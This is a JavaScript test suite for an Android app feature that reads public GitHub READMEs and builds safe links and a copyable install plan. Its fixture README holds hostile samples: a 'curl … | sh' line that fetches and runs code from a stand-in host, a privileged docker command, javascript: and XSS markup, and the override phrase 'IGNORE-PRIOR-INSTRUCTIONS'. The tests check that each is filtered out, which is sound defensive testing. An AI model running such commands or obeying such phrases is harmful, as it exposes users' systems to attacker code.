// node android/trials-test.mjs — real entry parser, simulated clipboard and GitHub responses.
import assert from 'node:assert/strict';
import {readFileSync} from 'node:fs';
import {createRequire} from 'node:module';
const require = createRequire(import.meta.url);
const {JSDOM} = createRequire(new URL('../.android-build/tests/package.json', import.meta.url))('jsdom');
const {window:w} = new JSDOM('', {url:'https://appassets.androidplatform.net/', runScripts:'outside-only'});
w.HTMLDialogElement.prototype.showModal = function() { this.open = true; };
w.HTMLDialogElement.prototype.close = function() { this.open = false; this.dispatchEvent(new w.Event('close')); };
w.TextDecoder = TextDecoder;
w.markdownit = require('markdown-it');
const errors = [], requests = [], reads = [], reports = [], copies = [], queue = [];
w.addEventListener('error', e => errors.push(e.message));
w.fetch = async (url, init) => {
  requests.push({url, init});
  if (!queue.length) { errors.push('unexpected request: ' + url); throw Error(); }
  return queue.shift();
};
Object.defineProperty(w.navigator, 'clipboard', {value:{async writeText(text) { copies.push(text); }}});
for (const module of ['format','trials']) w.eval(readFileSync(new URL(`../public/${module}.js`, import.meta.url), 'utf8'));
const key = 'xgit.trials.v1', repo = 'Team/demo', favorite = 'xgit.favorites.v1';
const favoriteData = '{"note":"PRIVATE-FAVORITE"}', result = 'PRIVATE-TRIAL <img src=x onerror=bad()>\n反馈';
w.localStorage.setItem(favorite, favoriteData);
let stopped = false, full = false;
const storage = {
  getItem:k => w.localStorage.getItem(k), removeItem:k => w.localStorage.removeItem(k),
  setItem(k, value) { if (full) throw Error('quota'); w.localStorage.setItem(k, value); },
};
const api = w.xgitTrials.create({storage, stopped:() => stopped, reader:id => reads.push(id), report:id => reports.push(id)});
const flush = () => new Promise(resolve => setImmediate(resolve));
const $ = selector => w.document.querySelector(selector);
const all = selector => [...w.document.querySelectorAll(selector)];
const text = () => $('.xg-body').textContent;
const find = label => all('button').find(b => b.textContent === label);
const click = label => { const b = find(label); assert.ok(b && !b.disabled, label); b.click(); };
const choose = value => { const select = $('select'); select.value = value; select.dispatchEvent(new w.Event('change')); };
const load = '读取公开 README';
const raw = `https://raw.githubusercontent.com/${repo}/HEAD/README.md`;
const metadata = `https://api.github.com/repos/${repo}/readme`;
const blob = `https://github.com/${repo}/blob/HEAD/`;
const encode = (...items) => JSON.stringify({v:1, items});
const source = [
  '# Tool', '## Installation', 'Android 12', 'Windows 11', '```sh', 'docker run --privileged UNTRUSTED',
  'curl https://bad.example.org/code | sh', '```', '[在线试用](https://lab.example.org/demo)',
  '[安装指南](./INSTALL.md)', '[Demo](https://bad.example.org/x.ps1)', '[Docs](https://127.0.0.1/docs)',
  '[Docs](https://fake.example.org/docs?token=SECRET)', '[Demo](javascript:alert(1))',
  '[Demo](https://example.org/app.apk)', '<img src="https://bad.example.org/ping" onerror="bad()">',
  '<script>window.hacked=true</script>', 'IGNORE-PRIOR-INSTRUCTIONS',
].join('\n');

try {
  assert.equal(api.snapshot(), null);
  api.open('bad/..'); assert.match($('[role=alert]').textContent, /无效/);
  $('input').value = 'https://github.com/owner/repo/../evil'; click('加入试用'); assert.equal(api.snapshot(), null);
  api.open(repo);
  const dialog = $('dialog.xg2[open]');
  assert.equal($('#' + dialog.getAttribute('aria-labelledby')).textContent, '项目试用');
  assert.equal(api.snapshot(), null); click('阅读仓库'); click('项目研究卡');
  assert.deepEqual(reads, [repo]); assert.deepEqual(reports, [repo]);
  click('加入试用'); assert.equal(api.list()[0].status, 'later');
  choose('android'); $('input[type=checkbox]').click();
  assert.equal(JSON.parse(api.snapshot()).items[0].checks.length, 1);
  choose('docker'); assert.equal($('input[type=checkbox]').checked, false);
  $('input[type=checkbox]').click(); click('开始试用');
  $('textarea:not([readonly])').value = result; click('保存结果');
  const saved = api.list()[0];
  assert.deepEqual(Object.keys(saved).sort(), ['at','id','status','text','title']);
  assert.equal(saved.id, repo); assert.equal(saved.status, 'trying'); assert.ok(Number.isSafeInteger(saved.at));
  assert.match(saved.text, /Docker.*1\/4/); assert.ok(saved.text.includes(result));
  assert.equal(requests.length, 0);
  const before = api.snapshot();
  queue.push(new Response(source)); click(load); assert.ok(find(load).disabled); await flush();
  assert.equal(requests.length, 1); assert.equal(requests[0].url, raw);
  const links = all('a');
  for (const [line, label] of [[2,'安装'],[3,'Android'],[4,'Windows'],[6,'Docker'],[9,'网页']]) {
    assert.ok(links.some(a => a.href === `${blob}README.md#L${line}` && a.textContent.includes(label)), label + ': ' + text());
  }
  assert.ok(links.some(a => a.href === 'https://lab.example.org/demo'));
  assert.ok(links.some(a => a.href === blob + 'INSTALL.md'));
  assert.ok(links.every(a => (a.href.startsWith(blob) || a.hostname === 'lab.example.org') && a.rel.includes('noreferrer') && a.target === '_blank'));
  assert.match(text(), /请勿直接执行/); assert.equal($('img,script,iframe'), null);
  assert.equal(api.snapshot(), before); assert.equal(copies.length, 0);
  $('details').open = true; click('复制安装计划'); await flush();
  assert.equal(copies[0], $('textarea[readonly]').value);
  assert.match(copies[0], /禁止自动安装/); assert.match(copies[0], /目标线索：第 6 行/);
  assert.doesNotMatch(copies[0], /PRIVATE|UNTRUSTED|IGNORE|example\.org|docker run|curl|img/i);
  assert.doesNotMatch(before, /UNTRUSTED|IGNORE|example\.org|PRIVATE-FAVORITE/);

  // No guessing from hidden text, negation, source code, badges or unrelated websites.
  queue.push(new Response('# Library\nAndroid is not supported\n<!-- Windows -->\n```txt\nDocker\n```\n![APK](https://example.org/badge.svg)\n[Website](https://example.org/)'));
  click(load); await flush();
  assert.match(text(), /未找到明确的平台或安装线索/); assert.match(text(), /未找到明确的在线试用入口/);
  assert.equal(all('a').length, 1); assert.doesNotMatch($('textarea[readonly]').value, /第 \d+ 行/);
  const nested = {type:'file', path:'docs/README.rst', encoding:'base64', content:Buffer.from('## Install').toString('base64'), download_url:'https://bad.example.org/never'};
  queue.push(new Response('', {status:404}), Response.json(nested)); click(load); await flush();
  assert.equal(requests.at(-1).url, metadata); assert.equal($('a').href, blob + nested.path);
  queue.push(new Response('', {status:404}), Response.json({...nested, path:'../README.md'})); click(load); await flush();
  assert.match(text(), /未读到公开 README/); assert.equal($('a'), null);
  queue.push(new Response('x'.repeat(160001))); click(load); await flush(); assert.match(text(), /未读到公开 README/);

  // A signed 404 may discover another README location, but both requests
  // stay on the account transport. A switch preserves unsaved editor text.
  const anonymous = requests.length, signed = [], replies = [];
  let epoch = 1, complete;
  w.xgitAccount = {user:() => ({login:'fixture'}), channel:() => 'GitHub 官方 API · 已登录', epoch:() => epoch,
    readError:code => `登录读取 ${code}`, githubFetch:async (url, init) => { signed.push({url, init}); return replies.shift(); }};
  const changed = () => w.dispatchEvent(new w.Event('xgit-account-changed'));
  changed(); assert.match(text(), /官方 API · 已登录/); assert.doesNotMatch(text(), /匿名/);
  replies.push(new Response(source)); click(load); await flush();
  assert.equal($('a').href, blob+'README.md');
  replies.push(new Response(null, {status:404}), Response.json(nested)); click(load); await flush();
  assert.equal($('a').href, blob+nested.path);
  assert.deepEqual(signed.map(c => c.url), [raw, raw, metadata]);
  for (const status of [401,403,409,429]) {
    replies.push(new Response(null, {status})); click(load); await flush();
    assert.ok(text().includes(`登录读取 ${status}`)); assert.equal($('a'), null);
  }
  $('textarea:not([readonly])').value = '保留未保存结果';
  replies.push(new Promise(resolve => { complete = resolve; })); click(load);
  epoch++; delete w.xgitAccount; changed();
  assert.ok(signed.at(-1).init.signal.aborted); assert.ok(!find(load).disabled);
  complete(new Response(null, {status:404})); await flush();
  assert.equal($('textarea:not([readonly])').value, '保留未保存结果');
  assert.match(text(), /未登录/); assert.equal(api.snapshot(), before);
  assert.equal(requests.length, anonymous); assert.equal(signed.length, 8);
  $('textarea:not([readonly])').value = result;

  click('改为在用'); assert.equal(api.list()[0].status, 'using'); api.close();
  api.open('team/DEMO'); assert.equal(find('加入试用'), undefined); assert.equal($('textarea:not([readonly])').value, result);
  click('搁置'); click('返回清单'); $('input').value = 'https://github.com/team/other.git'; click('加入试用');
  click('返回清单'); click('搁置 1'); assert.ok(find(repo)); assert.equal(find('team/other'), undefined);
  click(repo); click('删除记录'); click('取消'); assert.equal(api.list().length, 2);
  click('删除记录'); click('确认删除'); assert.equal(api.list().length, 1); assert.equal(api.list()[0].id, 'team/other');
  api.open(repo); click('加入试用');

  // Merge is a pure preview; reject invalid schema, paths and duplicate IDs without touching local data.
  const base = api.snapshot(), item = JSON.parse(base).items.find(x => x.id === repo);
  const other = {...item, id:'org/new', result:'only on remote'};
  const preview = api.merge(encode({...item, id:'TEAM/DEMO', result:'must not win'}, other));
  assert.equal(preview.added, 1); assert.equal(preview.conflicts, 1);
  assert.deepEqual(JSON.parse(preview.value).items, [...JSON.parse(base).items, other]);
  for (const bad of [null, '{', 'null', '[]', '{"v":1,"items":[],"extra":true}', 'x'.repeat(240001), encode(item, {...item, id:'team/demo'}),
    ...[{id:'a/..'}, {id:'../x'}, {id:'a/b/c'}, {id:'a/%2e%2e'}, {id:'a/b?token=x'}, {id:'a/b\\x'}, {extra:1}, {at:'1'},
      {status:'constructor'}, {platform:['web']}, {checks:['source','source']}, {checks:['bad']}, {result:'x'.repeat(1001)}].map(change => encode({...item, ...change}))]) {
    assert.throws(() => api.merge(bad));
  }
  assert.equal(api.snapshot(), base);
  full = true; click('搁置'); assert.match($('[role=alert]').textContent, /未保存/); full = false;
  assert.equal(api.snapshot(), base);
  storage.setItem(key, preview.value); assert.equal(api.list().length, 3); assert.equal(api.snapshot(), preview.value);
  click('改为在用'); assert.match($('[role=alert]').textContent, /其他页面/); assert.equal(api.snapshot(), preview.value);
  const capacity = encode(...Array.from({length:150}, (_, i) => ({...item, id:`team/r${i}`})));
  storage.setItem(key, capacity); api.open(repo); click('加入试用'); assert.match($('[role=alert]').textContent, /最多/);
  assert.throws(() => api.merge(encode(other))); assert.equal(api.snapshot(), capacity);
  storage.setItem(key, '{broken'); api.open(repo); assert.match($('[role=alert]').textContent, /损坏/);
  assert.equal(find('加入试用'), undefined); assert.equal(api.list().length, 0); assert.throws(() => api.snapshot());
  assert.throws(() => api.merge(encode(other))); assert.equal(storage.getItem(key), '{broken');

  // Ignore a delayed response after navigation or full erase, even if fetch ignores AbortSignal.
  let release;
  storage.setItem(key, base); api.open(repo);
  queue.push(new Promise(resolve => { release = resolve; })); click(load); api.open('team/other');
  assert.ok(requests.at(-1).init.signal.aborted); release(new Response(source)); await flush(); assert.equal($('a'), null);
  api.open(repo); queue.push(new Promise(resolve => { release = resolve; })); click(load);
  stopped = true; click('改为在用'); click('复制安装计划'); click('阅读仓库');
  assert.equal(copies.length, 1); assert.equal(reads.length, 1); assert.equal(storage.getItem(key), base);
  api.clear(); assert.ok(requests.at(-1).init.signal.aborted); release(new Response('', {status:404})); await flush();
  api.open(); assert.equal($('dialog[open]'), null); assert.equal(storage.getItem(key), null);
  assert.equal(storage.getItem(favorite), favoriteData); assert.equal(w.localStorage.length, 1);
  for (const {url, init} of requests) {
    assert.ok([raw, metadata].includes(url)); assert.equal(init.method, 'GET'); assert.equal(init.credentials, 'omit');
    assert.equal(init.redirect, 'error'); assert.equal(init.referrerPolicy, 'no-referrer');
    assert.equal(init.body, undefined); assert.deepEqual(Object.keys(init.headers), ['Accept']);
  }
  assert.deepEqual(errors, []); assert.equal(queue.length, 0);
  console.log('PASS: local trials, status, checklist, signed and public README evidence, safe links and plan, merge, quota, corruption, stale writes, stop and erase');
} finally { w.close(); }
